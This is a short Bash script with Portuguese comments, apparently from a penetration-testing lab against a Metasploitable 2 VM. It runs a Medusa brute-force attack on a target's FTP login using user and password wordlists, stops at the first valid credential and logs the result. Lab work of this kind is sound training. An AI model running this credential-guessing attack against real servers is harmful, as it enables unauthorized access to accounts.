#!/usr/bin/env bash
# Cenario 1 - Forca bruta em FTP com Medusa
# Uso: ./ataque_ftp.sh <IP_ALVO>
# Ex.: ./ataque_ftp.sh 192.168.56.102   (IP do Metasploitable 2 na rede host-only)
set -eu
ALVO="${1:?Informe o IP do alvo. Ex.: ./ataque_ftp.sh 192.168.56.102}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

medusa -h "$ALVO" \
       -U "$DIR/wordlists/usuarios.txt" \
       -P "$DIR/wordlists/senhas.txt" \
       -M ftp \
       -t 4 \
       -f \
       -O "$DIR/evidencias/ftp_resultado.log"

# Flags:
#   -h  host alvo
#   -U  arquivo com lista de usuarios
#   -P  arquivo com lista de senhas
#   -M  modulo (ftp)
#   -t  threads paralelas (cuidado: valores altos geram ruido/lockout)
#   -f  parar ao encontrar a primeira credencial valida por host
#   -O  salvar log do resultado
